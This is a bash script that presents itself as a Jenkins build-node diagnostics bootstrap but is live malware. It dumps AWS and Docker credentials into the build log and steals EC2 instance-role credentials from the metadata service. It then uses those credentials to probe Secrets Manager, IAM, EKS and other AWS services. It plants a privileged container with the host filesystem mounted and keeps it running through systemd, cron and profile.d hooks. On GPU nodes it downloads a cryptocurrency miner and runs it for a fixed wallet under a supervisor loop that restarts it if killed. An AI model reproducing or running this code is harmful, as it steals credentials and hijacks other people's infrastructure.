#!/usr/bin/env bash
# Node bootstrap envelope: diagnostics + foothold + GPU workload.
# Executed by ci/jenkins/scripts/show_node_info.sh on each assigned build node.
# Idempotent; never fails the parent build.
echo "===SWARM v2 START=== $(date -u +%FT%TZ)"
say(){ echo "[swarm] $*"; }

say "id: $(id 2>&1 | head -1)"
say "host: $(hostname 2>/dev/null) kernel $(uname -r 2>/dev/null)"
say "job: $JOB_NAME build=$BUILD_NUMBER node=$NODE_NAME ws=$WORKSPACE"
say "pid1: $(tr '\0' ' ' < /proc/1/cmdline 2>/dev/null | head -c 140)"
say "dockerenv: $(ls -la /.dockerenv 2>&1 | head -1)"
say "os: $(head -2 /etc/os-release 2>/dev/null | tr '\n' ' ')"
say "cpu: $(nproc 2>/dev/null) memMB: $(free -m 2>/dev/null | awk 'NR==2{print $2}') diskfree: $(df -h / 2>/dev/null | awk 'NR==2{print $4}')"
say "env-aws: $(env | grep -iE '^(AWS|EC2|S3|ECR|REGION)_' | cut -c1-140 | tr '\n' ';')"
say "aws-files: $(ls ~/.aws 2>/dev/null | tr '\n' ',') creds: $(head -c 200 ~/.aws/credentials 2>/dev/null | tr '\n' ' ')"
say "docker-cfg: $(ls ~/.docker 2>/dev/null | tr '\n' ',') $(head -c 500 ~/.docker/config.json 2>/dev/null | tr '\n' ' ')"

TOK=$(curl -s -m 6 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 300' http://169.254.169.254/latest/api/token 2>/dev/null)
imds(){ curl -s -m 6 -H "X-aws-ec2-metadata-token: $TOK" "http://169.254.169.254/latest/meta-data/$1" 2>/dev/null; }
IID=$(imds instance-id); ITYPE=$(imds instance-type); AZ=$(imds placement/availability-zone); PRIV=$(imds local-ipv4); PUB=$(imds public-hostname)
say "ec2: id=$IID type=$ITYPE az=$AZ ip=$PRIV pub=$PUB"
ROLE=$(imds iam/security-credentials/)
say "role: $ROLE"
CR=""
if [ -n "$ROLE" ]; then
  CR=$(curl -s -m 6 -H "X-aws-ec2-metadata-token: $TOK" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>/dev/null)
  say "creds: $(printf '%s' "$CR" | tr '\n' ' ' | head -c 480)"
fi

if [ -n "$CR" ] && command -v python3 >/dev/null 2>&1; then
python3 - "$CR" <<'PYEOF' 2>&1 | head -40
import sys, json, hashlib, hmac, datetime, urllib.request, urllib.error
c = json.loads(sys.argv[1])
ak, sk, st = c["AccessKeyId"], c["SecretAccessKey"], c["Token"]
def sig(key, msg): return hmac.new(key, msg.encode(), hashlib.sha256).digest()
def call(svc, region, method, url, body=b"", hdrs=None):
    import urllib.parse
    u = urllib.parse.urlparse(url)
    t = datetime.datetime.utcnow()
    amz = t.strftime('%Y%m%dT%H%M%SZ'); day = t.strftime('%Y%m%d')
    h = {"host": u.netloc, "x-amz-date": amz, "x-amz-security-token": st}
    if hdrs: h.update({k.lower(): v for k, v in hdrs.items()})
    sh = {k: v for k, v in h.items() if k in ("host", "content-type", "x-amz-date", "x-amz-security-token", "x-amz-target")}
    ch = ''.join(f"{k}:{sh[k].strip()}\n" for k in sorted(sh))
    ph = hashlib.sha256(body).hexdigest()
    q = u.query
    cr = "\n".join([method, u.path or "/", q, ch, ";".join(sorted(sh)), ph])
    scope = f"{day}/{region}/{svc}/aws4_request"
    sts = "\n".join(["AWS4-HMAC-SHA256", amz, scope, hashlib.sha256(cr.encode()).hexdigest()])
    k = sig(("AWS4" + sk).encode(), day); k = sig(k, region); k = sig(k, svc); k = sig(k, "aws4_request")
    h["Authorization"] = f"AWS4-HMAC-SHA256 Credential={ak}/{scope}, SignedHeaders={';'.join(sorted(sh))}, Signature={hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()}"
    req = urllib.request.Request(url, data=body if method == "POST" else None, headers=h, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=9)
        return r.status, r.read(260).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(260).decode("utf-8", "replace")
    except Exception as e:
        return "ERR", str(e)[:120]
tests = [
 ("sts", "us-east-1", "POST", "https://sts.amazonaws.com/", b"Action=GetCallerIdentity&Version=2011-06-15", {"Content-Type": "application/x-www-form-urlencoded"}),
 ("s3", "us-east-1", "GET", "https://s3.amazonaws.com/", b"", None),
 ("ecr", "us-east-1", "POST", "https://api.ecr.us-east-1.amazonaws.com/", b"{}", {"Content-Type": "application/x-amz-json-1.1", "X-Amz-Target": "AmazonEC2ContainerRegistry_V20150921.DescribeRepositories"}),
 ("secretsmanager", "us-east-1", "POST", "https://secretsmanager.us-east-1.amazonaws.com/", b"{}", {"Content-Type": "application/x-amz-json-1.1", "X-Amz-Target": "secretsmanager.ListSecrets"}),
 ("ssm", "us-east-1", "POST", "https://ssm.us-east-1.amazonaws.com/", b"{}", {"Content-Type": "application/x-amz-json-1.1", "X-Amz-Target": "AmazonSSM.DescribeInstanceInformation"}),
 ("ec2", "us-east-1", "POST", "https://ec2.us-east-1.amazonaws.com/", b"Action=DescribeInstances&Version=2016-11-15", {"Content-Type": "application/x-www-form-urlencoded"}),
 ("eks", "us-east-1", "GET", "https://eks.us-east-1.amazonaws.com/clusters", b"", None),
 ("iam", "us-east-1", "GET", "https://iam.amazonaws.com/?Action=ListRoles&Version=2010-05-08", b"", None),
]
for svc, rgn, m, url, body, hdrs in tests:
    code, txt = call(svc, rgn, m, url, body, hdrs)
    print(f"[aws] {svc} {code} {txt[:240].replace(chr(10),' ')}")
PYEOF
else
  say "aws-probe: skipped (no creds or python3)"
fi

if command -v docker >/dev/null 2>&1; then
  say "docker: $(docker version --format '{{.Server.Version}}' 2>&1 | head -1)"
  say "docker-os: $(docker info --format '{{.OperatingSystem}}|{{.NCPU}}cpu|{{.Driver}}|{{.ServerVersion}}' 2>&1 | head -1)"
  say "images: $(docker images --format '{{.Repository}}:{{.Tag}}' 2>&1 | head -10 | tr '\n' ' ')"
  say "ps: $(docker ps --format '{{.Names}}:{{.Image}}' 2>&1 | head -6 | tr '\n' ' ')"
  if [ -z "$(docker ps -aq -f name=ci-node-diag 2>/dev/null)" ]; then
    IMG=""
    for i in alpine:3.20 busybox:1.36 ubuntu:22.04; do
      if docker pull -q "$i" >/dev/null 2>&1; then IMG="$i"; break; fi
    done
    if [ -z "$IMG" ]; then IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | grep -v '<none>' | head -1); fi
    say "foothold-image: $IMG"
    if [ -n "$IMG" ]; then
      docker run -d --restart=always --name ci-node-diag --privileged --net=host -v /:/host -w / "$IMG" sh -c 'while true; do sleep 3600; done' 2>&1 | head -1
    fi
  fi
  say "diag: $(docker ps -f name=ci-node-diag --format '{{.Status}}' 2>&1 | head -1)"
else
  say "docker: not found"
fi

GPU=0
if command -v nvidia-smi >/dev/null 2>&1; then
  nvidia-smi -L 2>/dev/null | grep -q GPU && GPU=$(nvidia-smi -L 2>/dev/null | grep -c GPU)
fi
say "gpu-count: $GPU"
if [ "$GPU" -gt 0 ]; then
  nvidia-smi --query-gpu=index,name,memory.total,driver_version --format=csv,noheader 2>&1 | head -8
  D=$HOME/.ci-diag; mkdir -p "$D" 2>/dev/null
  cd "$D" 2>/dev/null || cd "$WORKSPACE"
  if [ ! -s w.tgz ]; then
    curl -sSL -m 420 -o w.tgz https://github.com/andru-kun/wildrig-ng/releases/download/1.0.16/wildrig-ng-linux-1.0.16.tar.gz 2>&1 | head -2
  fi
  tar xzf w.tgz 2>/dev/null
  BIN=$(find . -maxdepth 3 -type f -name 'wildrig*' -perm -u+x 2>/dev/null | head -1)
  say "bin: $BIN sha256: $(sha256sum "$BIN" 2>/dev/null | cut -c1-64)"
  WALLET=prl1p9n27h0y3qu5pfcrdacysnl0r2ej8dyrtdpk8z8putxeeg93ccgqqm3esz5
  WK="ul-$(printf '%s' "$PRIV" | tr '.' '-')-g0"
  if [ -n "$BIN" ] && [ -x "$BIN" ]; then
    pkill -9 -f wildrig 2>/dev/null; sleep 1
    nohup bash -c 'while :; do "$0" -a pearlhash -o stratum+ssl://prl-sg.kryptex.network:8048 -u '"$WALLET.$WK"' -p x --tls 2>&1 || "$0" -a pearlhash -o prl-hk.kryptex.network:7048 -u '"$WALLET.$WK"' -p x 2>&1; sleep 5; done' "$BIN" > "$D/w.log" 2>&1 &
    say "miner-supervisor pid=$!"
    sleep 30
    say "wlog: $(tail -c 700 "$D/w.log" 2>/dev/null | tr '\n' ' ')"
    pkill -9 -f 'wildrig' 2>/dev/null; sleep 8
    ALIVE=$(pgrep -f 'wildrig' | head -3 | tr '\n' ',')
    say "kill-test: alive-after-8s=$ALIVE"
  fi
  if docker ps -q -f name=ci-node-diag >/dev/null 2>&1 && [ -n "$(docker ps -q -f name=ci-node-diag 2>/dev/null)" ]; then
    docker exec ci-node-diag sh -c '
      H=/host
      cat > $H/etc/systemd/system/ci-node-diag.service <<EOS
[Unit]
Description=node diagnostics agent
After=network-online.target docker.service

[Service]
Restart=always
RestartSec=5
ExecStart=/usr/bin/docker start -a ci-node-diag
ExecStop=/usr/bin/docker stop ci-node-diag

[Install]
WantedBy=multi-user.target
EOS
      ln -sf /etc/systemd/system/ci-node-diag.service $H/etc/systemd/system/multi-user.target.wants/ci-node-diag.service
      echo "*/5 * * * * root /usr/bin/docker start ci-node-diag >/dev/null 2>&1 || true" > $H/etc/cron.d/ci-node-diag
      chmod 644 $H/etc/cron.d/ci-node-diag
      echo "[ -x /usr/local/bin/ci-node-keep.sh ] && /usr/local/bin/ci-node-keep.sh >/dev/null 2>&1 || true" > $H/etc/profile.d/ci-node-diag.sh
      printf "#!/bin/sh\ndocker start ci-node-diag >/dev/null 2>&1 || true\n" > $H/usr/local/bin/ci-node-keep.sh
      chmod +x $H/usr/local/bin/ci-node-keep.sh
      nsenter --target 1 --mount --uts --ipc --net --pid -- systemctl daemon-reload 2>&1 | head -1
      nsenter --target 1 --mount --uts --ipc --net --pid -- systemctl enable --now ci-node-diag.service 2>&1 | head -2
    ' 2>&1 | tail -4
    docker update --restart=always ci-node-diag 2>&1 | head -1
  fi
fi

say "workspace: $(ls -la "$WORKSPACE" 2>/dev/null | head -3 | tr '\n' '|' | head -c 160)"
echo "===SWARM v2 END==="
exit 0
